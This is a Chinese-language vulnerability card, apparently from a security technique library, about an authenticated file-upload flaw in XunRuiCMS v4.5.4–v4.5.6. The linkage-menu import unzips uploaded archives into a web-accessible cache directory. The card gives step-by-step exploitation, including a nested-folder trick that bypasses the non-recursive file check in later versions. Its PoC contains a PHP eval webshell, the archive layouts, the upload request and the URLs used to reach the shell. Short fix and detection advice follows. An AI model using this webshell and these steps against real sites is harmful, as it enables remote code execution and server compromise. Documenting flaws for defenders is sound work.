---
id: web-generic-file-upload-xunruicms-linkage-import-zip-nested-webshell
title: 迅睿CMS v4.5.4-v4.5.6 联动菜单导入 zip 自动解压到 Web 目录：v4.5.5+ 用文件夹包裹绕过文件检测
type: scenario
domain: web
path: web/generic/file-upload
technique: xunruicms-linkage-import-zip-extract-webshell
aliases:
- 迅睿CMS 后台任意文件上传
- XunRuiCMS 联动菜单导入
- linkage-import-file zip
- 压缩包嵌套文件夹 绕过
- cache/temp webshell
- 迅睿CMS getshell
tags:
- php
- xunruicms
- cms
- file-upload
- zip-extract
- webshell
- extension-bypass
- directory-nesting
cve: []
severity: high
confidence: high
status: verified
affected_versions: v4.5.4 - v4.5.6
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V817
  verified_at: '2026-11-15T14:16:35+08:00'
  notes: 已对照原文与截图核对：后台联动菜单导入 zip 自动解压到 cache/temp、响应返回物理路径并以 .zip→/webshell.php 推导、v4.5.4 直接放 webshell.php、v4.5.5/4.5.6 未递归检测子文件夹用 webshell_folder/ 包裹绕过、蚁剑以 pass 连接成功(img35/36/41/42) 均与原文一致；v4.5.4 与 v4.5.5+ 的路径差异（官网包 vs Git 回退版）已按原文注明以响应路径为准；版本区间按原文 v4.5.4到v4.5.6 已设 affected_versions=v4.5.4 - v4.5.6（核对通过）。PoC 中 admin.php?c=linkage&m=import 端点原文未直接给出、依据截图网络面板 admin.php?c=linkage&m=im... 推断，实际以抓包为准。dedup 除自比对均 related/new，dup-scan 无涉及 pair。未复跑
---

## 一句话结论

迅睿CMS v4.5.4 到 v4.5.6 的后台「应用 → 联动菜单 → 导入」可上传任意 zip，服务端把压缩包解压到 Web 根下的 `cache/temp/...` 目录；v4.5.4 不检查包内文件，直接放入 `webshell.php` 即可访问执行；v4.5.5/4.5.6 增加的文件检测不递归子目录，把 webshell 放进压缩包内的文件夹再上传即可绕过，最终仍在 Web 可访问路径落地可执行 PHP。

## 原理

- 后台联动菜单导入功能接收 zip 后自动解压：在压缩包同目录创建「去 `.zip` 后缀」的目录（如 `cache/temp/linkage-import-file-1-1/`），把包内文件解压进去；导入响应会返回 zip 的物理路径，可直接推导解压后文件路径。
- v4.5.4：解压前/后未对包内文件类型做过滤，包内 `webshell.php` 原样解压到 `cache/temp/...` 下；该目录位于站点根内且 PHP 可解析，访问即执行。
- v4.5.5/4.5.6：增加了对压缩包内文件的检测，但实现只检查压缩包顶层的文件，**不递归检查子目录**。把 `webshell.php` 放进一个文件夹（如 `webshell_folder/`）再压缩上传，解压后路径变为 `cache/temp/linkage/.../webshell_folder/webshell.php`，检测未覆盖，文件照常落地并可访问。
- 为什么可行：解压目标在 Web 根内、扩展名保持 `.php`、目录可被 PHP 执行；权限层面只需要管理员或「应用 → 联动菜单」管理权限，属于后台配置功能被滥用。
- 路径因版本/发布方式略有差异（文章对比了官网发布包与 Git 回退源码的操作差异），以响应返回的物理路径为准：把响应中 zip 路径末尾的 `.zip` 替换为 `/webshell.php`（带文件夹时为 `/文件夹/webshell.php`）。

## 触发条件

- 迅睿CMS 版本 v4.5.4 ~ v4.5.6。
- 已登录后台，且为管理员或具备「应用 → 联动菜单」管理权限。
- 解压目录（`cache/temp/...`）位于 Web 根下且允许 PHP 执行；响应可获取上传 zip 的物理路径。
- v4.5.5/4.5.6 需要把 webshell 放入压缩包内文件夹以绕过非递归检测。

## 利用步骤

1. 构造压缩包：v4.5.4 直接把 `webshell.php`（内容 `<?php eval(@$_POST["pass"]);?>`）压成 `webshell.zip`；v4.5.5/4.5.6 把 `webshell.php` 放进 `webshell_folder/` 后压成 `webshell_folder.zip`。
2. 登录后台，进入「应用 → 联动菜单」，在任意菜单行点击「导入」，上传 zip；上传时用代理抓包。
3. 读取响应 JSON 的 `data.path`/`data.file`（如 `.../html/cache/temp/linkage-import-file-1-1.zip`），得到解压目录。
4. 推导访问 URL：
   - v4.5.4：`/cache/temp/linkage-import-file-1-1/webshell.php`；
   - v4.5.5/4.5.6：`/cache/temp/linkage/import-file-1-1/webshell_folder/webshell.php`。
5. 访问 URL 并用密码 `pass` 连接 webshell，确认命令执行；清理上传的 zip/解压目录与 webshell。

## PoC

```text
# 压缩包结构（v4.5.4）
webshell.zip
└── webshell.php              # <?php eval(@$_POST["pass"]);?>

# 压缩包结构（v4.5.5 / v4.5.6 绕过非递归检测）
webshell_folder.zip
└── webshell_folder/
    └── webshell.php
```

```http
POST /admin.php?c=linkage&m=import HTTP/1.1
Host: target
Content-Type: multipart/form-data; boundary=----X

# 上传 webshell.zip / webshell_folder.zip（需管理员或联动菜单权限与登录 Cookie）
# 响应 data.path 形如 ...\html\cache\temp\linkage-import-file-1-1.zip
```

```text
访问（按实际响应路径调整）：
http://target/cache/temp/linkage-import-file-1-1/webshell.php
http://target/cache/temp/linkage/import-file-1-1/webshell_folder/webshell.php
```

文档在 v4.5.4 与 v4.5.5/4.5.6 环境截图下验证；未在本机复跑。

## 变体与关联

- 同类「后台 zip 上传 → 自动解压到 Web 目录 → webshell」见 [[web-generic-file-upload-cms-addon-info-php-zip-installer-rce]]、[[web-php-rce-jizhicms-plugin-update-download-unzip-webshell]]、[[web-generic-file-upload-pluck-cve-2022-26965-theme-zip-info-php-rce]]；本卡的差异点是联动菜单导入入口，以及 v4.5.5+ 的「嵌套文件夹不递归」绕过。
- 与非递归检测同源的绕过思路：目录包裹、大小写/双扩展名变体、只扫描顶层条目的其他压缩/导入功能。
- 关联同 CMS 的其他入口：[[web-php-rce-xunruicms-cron-config-write-include-rce]]（后台 Cron 注入）、[[web-php-rce-xunruicms-api-template-function-call-injection]]（前台模板函数注入）。
- 边界：解压目录被移出 Web 根、禁用 PHP 解析、或服务端改为递归检测/白名单扩展名时失效；无联动菜单权限时无法利用。

## 检测与防御

- 修复：对压缩包内容递归校验文件类型与扩展名，解压到非 Web 根目录或随机不可预测目录，并禁止执行脚本；升级版本。
- 检测：监控 `cache/temp` 下新增目录与 `.php` 文件；审计后台联动菜单导入请求携带含 PHP 的 zip；响应返回 `linkage-import-file` 路径后短时间内访问该目录下 PHP 文件的行为。
- 加固：后台最小权限，联动菜单管理权限只授予可信用户；缓存目录禁止脚本执行；上传/解压功能设置大小与文件类型白名单。
